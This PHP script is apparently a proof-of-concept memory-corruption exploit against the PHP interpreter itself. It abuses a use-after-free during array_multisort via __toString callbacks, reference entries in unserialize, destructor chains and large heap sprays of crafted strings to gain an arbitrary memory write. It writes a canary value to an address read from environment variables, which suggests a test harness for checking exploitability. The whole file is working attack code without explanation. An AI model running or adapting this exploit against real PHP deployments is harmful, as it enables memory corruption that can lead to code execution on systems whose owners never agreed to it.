<?php
error_reporting(0);

$addr_str = getenv('WRITE_TARGET_ADDR');
if ($addr_str === false) exit(1);
$target = intval($addr_str, 16);

$canary_raw = getenv('WRITE_CANARY');
if ($canary_raw === false) exit(1);
$canary = hex2bin($canary_raw);
$canary_len = strlen($canary);
if ($canary_len === 0) exit(0);

gc_disable();
$GLOBALS['_ca'] = [];
$GLOBALS['_cb'] = [&$GLOBALS['_ca']];
$GLOBALS['_ca'][] = &$GLOBALS['_cb'];

class X {
    public static int $x_count = 0;
    public static array $spray = [];
    public function __destruct() {
        self::$x_count++;
        if (self::$x_count > 128) return;
        @unserialize('a:1:{i:0;s:4:"AAAA";}');
        @unserialize('a:2:{i:0;O:5:"Probe":0:{};i:0;i:0;}');
    }
}

class Probe {
    public static int $p_count = 0;
    public static bool $done = false;

    public function __destruct() {
        self::$p_count++;
        if (self::$p_count > 70 || self::$done) return;
        if (self::$p_count <= 50) return;

        $target = $GLOBALS['target'];
        $canary = $GLOBALS['canary'];
        $canary_len = $GLOBALS['canary_len'];
        $r_values = [259, 264, 269, 274, 279, 284, 289, 294];

        if (self::$p_count <= 60) {
            $ref_ptr = $target - 8;
            $addr_bytes = pack("P", $ref_ptr);
            $base = str_repeat("\x00", 295);
            for ($j = 0; $j < 8; $j++) { $base[40 + $j] = $addr_bytes[$j]; }
            $base[48] = "\x0a";
            $base[49] = "\x03";
            X::$spray = [];
            for ($i = 0; $i < 8000; $i++) {
                $s = $base;
                $s[0] = chr($i & 0xff);
                $s[1] = chr(($i >> 8) & 0xff);
                X::$spray[] = $s;
            }
            foreach ($r_values as $r) {
                $result = @unserialize("a:1:{i:0;R:$r;}");
                if (is_array($result)) {
                    $GLOBALS['_ca'][] = $result;
                }
            }
            return;
        }

        foreach ($r_values as $r) {
            $ref_ptr = $target - 24;
            $addr_bytes = pack("P", $ref_ptr);
            $base = str_repeat("\x00", 295);
            for ($j = 0; $j < 8; $j++) { $base[40 + $j] = $addr_bytes[$j]; }
            $base[48] = "\x0a";
            $base[49] = "\x03";
            X::$spray = [];
            for ($i = 0; $i < 8000; $i++) {
                $s = $base;
                $s[0] = chr($i & 0xff);
                $s[1] = chr(($i >> 8) & 0xff);
                X::$spray[] = $s;
            }
            $result1 = @unserialize("a:1:{i:0;R:$r;}");
            if (is_array($result1)) {
                $GLOBALS['_ca'][] = $result1;
            }

            $str_ptr = $target - 24;
            $addr_bytes2 = pack("P", $str_ptr);
            $base2 = str_repeat("\x00", 295);
            for ($j = 0; $j < 8; $j++) { $base2[40 + $j] = $addr_bytes2[$j]; }
            $base2[48] = "\x06";
            $base2[49] = "\x01";
            X::$spray = [];
            for ($i = 0; $i < 8000; $i++) {
                $s = $base2;
                $s[0] = chr($i & 0xff);
                $s[1] = chr(($i >> 8) & 0xff);
                X::$spray[] = $s;
            }
            $result2 = @unserialize("a:1:{i:0;R:$r;}");
            if (!is_array($result2)) continue;
            $ref = &$result2[0];
            if (!is_string($ref)) continue;

            for ($i = 0; $i < $canary_len; $i++) {
                @($ref[$i] = $canary[$i]);
            }
            self::$done = true;
            return;
        }
    }
}

class Fake {
    public $pad;
    function __toString() { return "x"; }
}

class Evil {
    public $arr_ref;
    public static bool $freed = false;
    public static array $spray_fakes = [];

    function __toString() {
        if (!self::$freed && $this->arr_ref !== null) {
            self::$freed = true;
            $GLOBALS['_keepalive'] = $this;

            self::$spray_fakes = array_fill(0, 4000, null);

            for ($k = 9; $k >= 0; $k--) {
                $GLOBALS['a'][$k] = null;
            }

            for ($i = 0; $i < 4000; $i++) {
                $f = new Fake();
                $f->pad = $GLOBALS['target'];
                self::$spray_fakes[$i] = $f;
            }

            $n = 128;
            $payload = "a:" . ($n * 2) . ":{";
            for ($i = 0; $i < $n; $i++) {
                $payload .= "i:$i;O:1:\"X\":0:{}";
                $payload .= "i:$i;i:0;";
            }
            $payload .= "}";
            @unserialize($payload);
        }
        return "x";
    }
}

$a = [];
for ($i = 0; $i < 10; $i++) {
    $o = new Evil();
    $o->arr_ref = true;
    $a[] = $o;
}
unset($o);
$GLOBALS['a'] = &$a;

register_shutdown_function(function() { exit(0); });

array_multisort($a, SORT_STRING);
exit(0);
